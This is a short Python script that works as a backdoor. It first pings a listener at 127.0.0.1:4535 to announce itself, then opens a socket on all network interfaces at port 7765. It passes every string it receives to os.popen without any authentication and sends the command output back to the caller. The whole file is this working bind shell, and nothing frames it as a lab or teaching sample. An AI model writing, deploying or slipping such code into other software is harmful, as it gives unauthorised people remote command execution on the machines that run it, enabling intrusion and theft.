import socket
import os

in_i = "127.0.0.1"
p_p = 4535

def inform():

    serv_sock_v = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    serv_sock_v.connect((in_i,p_p))
    serv_sock_v.close()

inform()


server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

# Bind the socket to an IP address and port
server_socket.bind(('0.0.0.0', 7765))  # 0.0.0.0 = listen on all network interfaces

# Start listening for connections
server_socket.listen(1)

# Accept a connection
client_socket, client_address = server_socket.accept()

# Receive and send data
while True:
    data = client_socket.recv(1024).decode()
    if data == 'exit':
        break

    stream = os.popen(data)
    output = stream.read() + "\n"
    stream.close()
    client_socket.send(output.encode())

# Clean up
client_socket.close()
server_socket.close()

